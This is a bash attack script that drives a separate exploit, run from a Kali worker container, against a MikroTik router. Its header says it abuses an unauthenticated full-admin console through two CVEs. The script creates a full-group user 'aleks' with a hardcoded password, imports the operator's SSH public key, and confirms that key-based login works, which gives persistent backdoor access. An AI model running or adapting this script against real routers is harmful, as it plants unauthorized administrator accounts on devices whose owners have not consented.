#!/usr/bin/env bash
# Create MikroTik user 'aleks' (group full, password aleks.1234) and import the
# operator's SSH public key, via the proven unauthenticated full-admin console
# (CVE-2026-67279 + CVE-2026-86060), then verify key-based SSH login.
#
# Host side (this repo): result2/add_user.sh
# Worker side: result2/mikrotik_add_user.py (needs paramiko -> Cairn worker image)
#
# Usage:
#   WORKER=cairn-dispatch-proj_004 ./result2/add_user.sh
#
# State change: one new RouterOS user + one imported SSH key. Nothing else.

set -euo pipefail

WORKER="${WORKER:-cairn-dispatch-proj_004}"
HERE="$(cd "$(dirname "$0")" && pwd)"
PUBKEY="${PUBKEY:-$HOME/.ssh/id_rsa.pub}"
PRIVKEY="${PRIVKEY:-$HOME/.ssh/id_rsa}"
ROUTER="${ROUTER:-10.5.0.1}"
SSH_PORT="${SSH_PORT:-2222}"
RUSER="${RUSER:-aleks}"
RPASS="${RPASS:-aleks.1234}"
RGROUP="${RGROUP:-full}"
KNOWN_HOSTS="$HERE/known_hosts"

[ -f "$PUBKEY" ] || { echo "missing public key: $PUBKEY" >&2; exit 1; }
[ -f "$PRIVKEY" ] || { echo "missing private key: $PRIVKEY" >&2; exit 1; }
docker inspect -f '{{.State.Running}}' "$WORKER" 2>/dev/null | grep -qx true || {
  echo "worker container not running: $WORKER" >&2; exit 1; }

echo "== public key to import =="
cat "$PUBKEY"

docker cp "$HERE/mikrotik_add_user.py" "$WORKER:/home/kali/workspace/mikrotik_add_user.py"
docker cp "$PUBKEY" "$WORKER:/home/kali/workspace/operator.pub"

echo
echo "== RouterOS: create user + import key =="
docker exec "$WORKER" python3 /home/kali/workspace/mikrotik_add_user.py \
  --pubkey-file /home/kali/workspace/operator.pub \
  --user "$RUSER" --password "$RPASS" --group "$RGROUP" \
  --host "$ROUTER" --port "$SSH_PORT"

echo
echo "== SSH verification (key auth, one command: /system resource print) =="
set +e
out=$(ssh -o BatchMode=yes -o IdentitiesOnly=yes -o StrictHostKeyChecking=accept-new \
    -o UserKnownHostsFile="$KNOWN_HOSTS" -o ConnectTimeout=10 \
    -i "$PRIVKEY" -p "$SSH_PORT" "$RUSER@$ROUTER" "/system resource print" 2>&1)
status=$?
set -e
printf '%s\n' "$out"
echo "ssh exit status: $status"
if [ "$status" -eq 0 ] && printf '%s' "$out" | grep -q "version"; then
  echo "OK: key-based SSH login as '$RUSER' works"
else
  echo "FAILED: key-based SSH login as '$RUSER' did not succeed (exit $status)" >&2
  exit 1
fi
